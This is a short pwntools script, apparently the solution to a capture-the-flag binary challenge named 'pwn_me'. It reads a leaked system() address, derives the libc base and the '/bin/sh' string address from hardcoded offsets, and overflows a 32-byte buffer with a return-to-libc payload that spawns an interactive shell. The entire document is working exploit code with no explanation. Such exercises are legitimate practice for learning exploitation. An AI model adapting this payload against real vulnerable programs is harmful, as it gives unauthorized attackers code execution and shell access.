from pwn import *

context.binary = './pwn_me'
libc = ELF('/lib32/libc.so.6')

p = process('./pwn_me')

p.recvuntil("System is at: ")
leak = int(p.recvline().strip(), 16)

system_offset = 0x3a950
binsh_offset  = 0x15910b

libc_base = leak - system_offset
binsh     = libc_base + binsh_offset

payload  = b"A" * 32
payload += p32(leak)
payload += p32(0xdeadbeef)
payload += p32(binsh)

p.sendline(payload)
p.interactive()
